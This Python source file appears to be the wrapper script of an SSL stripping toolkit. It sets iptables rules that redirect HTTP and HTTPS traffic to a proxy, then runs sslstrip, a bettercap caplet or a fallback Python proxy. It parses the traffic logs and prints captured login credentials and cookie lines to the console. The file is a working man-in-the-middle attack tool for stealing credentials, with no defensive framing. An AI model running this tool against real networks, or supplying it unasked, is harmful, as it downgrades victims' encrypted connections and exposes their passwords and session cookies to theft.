#!/usr/bin/env python3
"""
SSL Stripping wrapper with enhanced logging.
Uses sslstrip tool with custom monitoring and credential capture display.
"""

import os
import sys
import subprocess
import time
import signal
import re
import argparse
from threading import Thread

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from src.utils.config import (
    SSLSTRIP_PORT, SSLSTRIP_LOG_FILE,
    SSLSTRIP_PATH, BETTERCAP_PATH
)
from src.utils.logger import get_logger

# Global variables
running = True
logger = None
sslstrip_process = None


def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully"""
    global running
    print("\n[*] Stopping SSL stripping...")
    running = False


def check_tool_available():
    """
    Check if sslstrip or bettercap is available

    Returns:
        tuple: (tool_name, tool_path) or ("simple", None) for fallback
    """
    # Check for sslstrip
    if os.path.exists(SSLSTRIP_PATH):
        return ("sslstrip", SSLSTRIP_PATH)

    # Try to find sslstrip in PATH
    result = subprocess.run(['which', 'sslstrip'], capture_output=True, text=True)
    if result.returncode == 0:
        return ("sslstrip", result.stdout.strip())

    # Check for bettercap
    if os.path.exists(BETTERCAP_PATH):
        return ("bettercap", BETTERCAP_PATH)

    result = subprocess.run(['which', 'bettercap'], capture_output=True, text=True)
    if result.returncode == 0:
        return ("bettercap", result.stdout.strip())

    # Fallback to simple Python implementation
    return ("simple", None)


def setup_iptables():
    """Setup iptables rules to redirect traffic to sslstrip"""
    global logger

    print("[*] Setting up iptables rules...")

    try:
        # Flush existing NAT rules
        subprocess.run(['iptables', '-t', 'nat', '-F'], check=False)

        # Redirect HTTP (port 80) to sslstrip port
        subprocess.run([
            'iptables', '-t', 'nat', '-A', 'PREROUTING',
            '-p', 'tcp', '--dport', '80',
            '-j', 'REDIRECT', '--to-port', str(SSLSTRIP_PORT)
        ], check=True)

        # Redirect HTTPS (port 443) to sslstrip port
        subprocess.run([
            'iptables', '-t', 'nat', '-A', 'PREROUTING',
            '-p', 'tcp', '--dport', '443',
            '-j', 'REDIRECT', '--to-port', str(SSLSTRIP_PORT)
        ], check=True)

        print("[+] iptables rules configured")
        logger.info("iptables rules configured", port=SSLSTRIP_PORT)
        return True

    except subprocess.CalledProcessError as e:
        print(f"[-] Failed to setup iptables: {e}")
        logger.error("Failed to setup iptables", error=str(e))
        return False


def cleanup_iptables():
    """Remove iptables rules"""
    global logger

    print("[*] Cleaning up iptables rules...")

    try:
        # Flush NAT rules
        subprocess.run(['iptables', '-t', 'nat', '-F'], check=False)

        print("[+] iptables rules removed")
        logger.info("iptables rules cleaned up")

    except Exception as e:
        print(f"[-] Error cleaning up iptables: {e}")
        logger.error("Error cleaning up iptables", error=str(e))


def parse_sslstrip_log(line):
    """
    Parse sslstrip log line and extract interesting information

    Args:
        line: Log line from sslstrip

    Returns:
        dict with parsed information or None
    """
    # Pattern for POST data (credentials)
    post_pattern = r'POST Data \((.*?)\):'
    post_match = re.search(post_pattern, line)

    if post_match:
        url = post_match.group(1)
        # Extract key=value pairs
        data_pattern = r'(\w+)=([^&\s]+)'
        data_matches = re.findall(data_pattern, line)

        if data_matches:
            return {
                'type': 'credentials',
                'url': url,
                'data': dict(data_matches)
            }

    # Pattern for HTTPS stripping
    strip_pattern = r'Stripping (https://[^\s]+)'
    strip_match = re.search(strip_pattern, line)

    if strip_match:
        return {
            'type': 'strip',
            'url': strip_match.group(1)
        }

    return None


def monitor_sslstrip_output(process):
    """
    Monitor sslstrip output and display interesting events

    Args:
        process: subprocess.Popen object for sslstrip
    """
    global running, logger

    print("[*] Monitoring SSL stripping activity...\n")

    strip_count = 0
    credential_count = 0

    try:
        while running and process.poll() is None:
            line = process.stdout.readline()
            if not line:
                time.sleep(0.1)
                continue

            line = line.decode('utf-8', errors='ignore').strip()

            if not line:
                continue

            # Parse the log line
            parsed = parse_sslstrip_log(line)

            if parsed:
                if parsed['type'] == 'credentials':
                    credential_count += 1

                    print("\n" + "="*70)
                    print("[!] CREDENTIALS CAPTURED!")
                    print("="*70)
                    print(f"URL: {parsed['url']}")
                    print("Data:")
                    for key, value in parsed['data'].items():
                        print(f"  {key}: {value}")
                    print("="*70 + "\n")

                    logger.capture("Credentials captured",
                                   url=parsed['url'],
                                   data=parsed['data'])

                elif parsed['type'] == 'strip':
                    strip_count += 1

                    print(f"[*] HTTPS stripped: {parsed['url']}")

                    if strip_count % 5 == 0:
                        logger.attack("HTTPS URLs stripped", count=strip_count)

            # Also check for other interesting patterns
            if 'SECURE' in line.upper() or 'COOKIE' in line.upper():
                print(f"[*] {line}")

    except Exception as e:
        print(f"[-] Error monitoring output: {e}")
        logger.error("Error monitoring sslstrip output", error=str(e))

    print(f"\n[*] Total HTTPS URLs stripped: {strip_count}")
    print(f"[*] Total credentials captured: {credential_count}")

    logger.info("SSL stripping session ended",
                urls_stripped=strip_count,
                credentials_captured=credential_count)


def run_sslstrip():
    """
    Run sslstrip tool

    Returns:
        subprocess.Popen object or None
    """
    global logger

    print(f"[*] Starting sslstrip on port {SSLSTRIP_PORT}...")

    try:
        # Create log directory
        os.makedirs(os.path.dirname(SSLSTRIP_LOG_FILE), exist_ok=True)

        # Start sslstrip
        process = subprocess.Popen(
            ['sslstrip', '-l', str(SSLSTRIP_PORT), '-w', SSLSTRIP_LOG_FILE],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            bufsize=1
        )

        # Wait a moment to ensure it started
        time.sleep(1)

        if process.poll() is None:
            print(f"[+] sslstrip started successfully (PID: {process.pid})")
            logger.attack("SSL stripping started", pid=process.pid, port=SSLSTRIP_PORT)
            return process
        else:
            print("[-] sslstrip failed to start")
            return None

    except FileNotFoundError:
        print("[-] sslstrip not found. Please install it:")
        print("    sudo apt-get install sslstrip")
        return None

    except Exception as e:
        print(f"[-] Error starting sslstrip: {e}")
        logger.error("Failed to start sslstrip", error=str(e))
        return None


def run_bettercap():
    """
    Run bettercap as alternative to sslstrip

    Returns:
        subprocess.Popen object or None
    """
    global logger

    print(f"[*] Starting bettercap...")

    try:
        # Bettercap command for SSL stripping
        # Using caplet for SSL stripping
        caplet_content = """
set http.proxy.sslstrip true
set http.proxy.port """ + str(SSLSTRIP_PORT) + """
http.proxy on
"""

        # Write caplet to temp file
        caplet_file = '/tmp/sslstrip.cap'
        with open(caplet_file, 'w') as f:
            f.write(caplet_content)

        process = subprocess.Popen(
            ['bettercap', '-caplet', caplet_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            bufsize=1
        )

        time.sleep(2)

        if process.poll() is None:
            print(f"[+] bettercap started successfully (PID: {process.pid})")
            logger.attack("SSL stripping started (bettercap)", pid=process.pid)
            return process
        else:
            print("[-] bettercap failed to start")
            return None

    except Exception as e:
        print(f"[-] Error starting bettercap: {e}")
        logger.error("Failed to start bettercap", error=str(e))
        return None


def run_simple_proxy():
    """
    Run simple Python SSL stripping proxy (fallback)

    Returns:
        subprocess.Popen object or None
    """
    global logger

    print(f"[*] Starting simple Python SSL stripping proxy...")

    try:
        # Start simple proxy - let it print directly to console
        process = subprocess.Popen(
            ['python3', 'src/simple_sslstrip.py', '--port', str(SSLSTRIP_PORT)]
            # No stdout/stderr capture - let output go directly to console
        )

        time.sleep(2)

        if process.poll() is None:
            print(f"[+] Simple proxy started (PID: {process.pid})")
            logger.attack("SSL stripping started (simple proxy)", pid=process.pid, port=SSLSTRIP_PORT)
            return process
        else:
            print("[-] Simple proxy failed to start")
            print("[-] Check console output above for errors")
            return None

    except Exception as e:
        print(f"[-] Error starting simple proxy: {e}")
        logger.error("Failed to start simple proxy", error=str(e))
        return None


def main():
    """Main function"""
    global running, logger, sslstrip_process

    parser = argparse.ArgumentParser(
        description='SSL Stripping wrapper with enhanced logging',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )

    parser.add_argument(
        '--port', '-p',
        type=int,
        default=SSLSTRIP_PORT,
        help=f'Port for SSL stripping proxy (default: {SSLSTRIP_PORT})'
    )

    parser.add_argument(
        '--no-iptables',
        action='store_true',
        help='Skip iptables configuration (assume already configured)'
    )

    args = parser.parse_args()

    # Check for root privileges
    if os.geteuid() != 0:
        print("[-] This script requires root privileges!")
        print("[-] Please run with sudo")
        sys.exit(1)

    # Initialize logger
    logger = get_logger()

    print("\n" + "="*70)
    print("SSL STRIPPING ATTACK")
    print("="*70)
    print(f"Proxy Port: {args.port}")
    print("="*70 + "\n")

    # Check for available tools
    tool_name, tool_path = check_tool_available()

    if tool_name == "simple":
        print(f"[+] Using tool: Simple Python Proxy (fallback)")
        print("[!] Note: For production use, install sslstrip or bettercap")
    else:
        print(f"[+] Using tool: {tool_name} ({tool_path})")

    # Setup iptables
    if not args.no_iptables:
        if not setup_iptables():
            print("[-] Failed to setup iptables. Exiting.")
            sys.exit(1)

    # Register signal handlers
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    # Start the tool
    if tool_name == 'sslstrip':
        sslstrip_process = run_sslstrip()
    elif tool_name == 'bettercap':
        sslstrip_process = run_bettercap()
    elif tool_name == 'simple':
        sslstrip_process = run_simple_proxy()

    if not sslstrip_process:
        print("[-] Failed to start SSL stripping tool")
        cleanup_iptables()
        sys.exit(1)

    # Start monitoring thread (only for external tools, simple proxy has own output)
    if tool_name != 'simple':
        monitor_thread = Thread(target=monitor_sslstrip_output, args=(sslstrip_process,))
        monitor_thread.daemon = True
        monitor_thread.start()

    print("[*] SSL stripping active. Press Ctrl+C to stop.\n")

    try:
        # Wait for process or interruption
        while running and sslstrip_process.poll() is None:
            time.sleep(1)

    except KeyboardInterrupt:
        print("\n[*] Interrupted by user")

    finally:
        print("\n[*] Cleaning up...")

        # Stop the process
        if sslstrip_process and sslstrip_process.poll() is None:
            sslstrip_process.terminate()
            try:
                sslstrip_process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                sslstrip_process.kill()

        # Cleanup iptables
        if not args.no_iptables:
            cleanup_iptables()

        logger.success("SSL stripping stopped")
        print("[+] Cleanup completed\n")


if __name__ == '__main__':
    main()
